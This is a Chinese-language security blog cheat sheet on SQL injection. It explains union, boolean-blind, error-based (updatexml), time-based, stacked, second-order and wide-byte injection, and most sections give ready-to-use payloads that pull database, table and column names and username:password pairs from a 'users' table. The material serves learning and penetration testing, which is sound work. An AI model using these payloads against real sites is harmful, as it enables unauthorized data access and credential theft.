---
title: "SQL 注入"
description: "SQL 注入的类型、判断方法与常用 payload 速查。"
date: 2026-11-28
category: "安全"
tags: [SQL注入, Web安全]
---

## 一句话定义

把用户输入当成 SQL 代码执行，没有做过滤和预编译。

## 成立的条件

1. 参数用户可控
2. 参数会被带入数据库查询

## 按数据类型分

- **数字型**：参数没有引号包裹
- **字符型**：参数被引号包裹

## 怎么判断有没有注入

- **数字型**：`/1` 和 `/0` 回显不一样；或者 `id=1 and 1=1` 与 `id=1 and 1=2` 回显不一样
- **字符型**：`'` 和 `''` 回显不一样
- 加什么回显都一样，就寄了

### 排序注入（ORDER BY）

```text
asc,1
asc,0
desc,1
desc,0
asc,exp(999)
asc,exp(9)
asc,sleep(3)
```

## 注释符

- 单行注释：`--+`、`-- `（`--` 后要跟空格）、`#`
- 多行注释：`/* ...... */`

## Union 联合注入

含义：用 `union select` 把两个表联合查询，两个表的字段数必须相同。

### limit 的三种写法

- `limit a`：限定查询 a 条
- `limit a,b`：从第 a 行开始，查 b 条
- `limit a offset b`：从第 b 条开始，查 a 条

### 获取信息

```text
数据库名：?id=-1 union select 1, database(), 3 --+
表名：    ?id=-1 union select 1, group_concat(table_name), 3 from information_schema.tables where table_schema=database() --+
字段名：  ?id=-1 union select 1, group_concat(column_name), 3 from information_schema.columns where table_name='users' and table_schema=database() --+
表内容：  ?id=-1' union select 1,2,group_concat(username,password) from users --+
```

## 布尔盲注

含义：页面不回显数据库信息，通常只显示对或错。

常用函数：

- `if(a,b,c)`：a 正确返回 b，否则返回 c
- `length(a)`：a 的长度
- `substr(a,b,c)`：从 a 的第 b 位开始截取，长度 c

### 获取数据库名

```text
长度：?id=1 and length(database())=1
字符：?id=1 and substr(database(),1,1)='a'
```

### 获取表名

```text
表总数：      ?id=1 and (select count(table_name) from information_schema.tables where table_schema=database()) > 5 --+
第一张表长度：?id=1 and length((select table_name from information_schema.tables where table_schema=database() limit 0,1)) > 6 --+
第一位字符：  ?id=1 and ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1), 1, 1)) > 100 --+
```

### 获取字段名

```text
字段总数：?id=1 and (select count(column_name) from information_schema.columns where table_name='users') > 5 --+
长度：    ?id=1 and length((select column_name from information_schema.columns where table_name='users' limit 0,1)) > 5 --+
字符：    ?id=1 and ascii(substr((select column_name from information_schema.columns where table_name='users' limit 0,1), 1, 1)) > 100 --+
```

### 获取表内容

```text
总数：?id=1 and (select count(*) from users) > 10 --+
长度：?id=1 and length((select concat(username, 0x3a, password) from users limit 0,1)) > 10 --+
字符：?id=1 and ascii(substr((select concat(username, 0x3a, password) from users limit 0,1), 1, 1)) > 100 --+
```

## 报错注入

含义：数据库遇到语法错误会返回报错信息，把查询结果塞进报错里带出来。

判断：输入单引号出现报错，拼接语句能带入执行，就存在报错注入。

`updatexml(a,b,c)`：a 是 XML 内容，b 是要更新的位置（XPATH 路径），c 是更新后的内容。利用第二个参数会校验 XPATH 格式这一点，让查询结果触发报错。

```text
通用：    and updatexml(1, concat(0x7e, 你的查询语句, 0x7e), 1)
数据库名：?id=1 and updatexml(1, concat(0x7e, database(), 0x7e), 1) --+
表名：    ?id=1 and updatexml(1, concat(0x7e, (select group_concat(table_name) from information_schema.tables where table_schema=database()), 0x7e), 1) --+
字段名：  ?id=1 and updatexml(1, concat(0x7e, (select group_concat(column_name) from information_schema.columns where table_name='users' and table_schema=database()), 0x7e), 1) --+
表内容：  ?id=1 and updatexml(1, concat(0x7e, (select concat(username, 0x3a, password) from users limit 0,1), 0x7e), 1) --+
```

## 时间盲注

盲注的一种。当注入点无法用布尔型取数据时，把「成功就显示」换成「成功就延时」。

`sleep(a)`：数据库延时 a 秒再返回。

```text
判断：  id=1' and sleep(5) --+        有延时说明存在
取数据：1' and if(substr(database(),1,1)='s',sleep(5),0) --+
```

## 堆叠注入

可以一次执行多条 SQL 语句，语句之间用分号隔开。

## 二次注入

把会导致注入的字符先存进数据库，等这个恶意字符再次被调用时触发注入。

## 宽字节注入

产生原因：数据库编码和 PHP 编码设置成了不同的编码。

Big5 和 GBK 字符集可能存在宽字节注入，UTF-8 和 GB2312 没有。MySQL 在使用 GBK 编码时，会把两个字节当作一个汉字。

- **思路一**：`%df` 吃掉 `\`。`urldecode('%27')` 得到 `'`，转义后变成 `\'`；在前面加 `%df`，形成 `%df%5c%27`，MySQL 在 GBK 下把前两个字节当成一个汉字，`%27` 就单独成了 `'`。
- **思路二**：把 `\'` 里的 `\` 过滤掉。构造 `%**%5c%5c%27`，后面的 `%5c` 会被前面的 `%5c` 注释掉。

---

原理、类型分类、绕 WAF、提权与 sqlmap 的完整梳理见 [SQL 注入专题](/notes/sql注入专题/)。
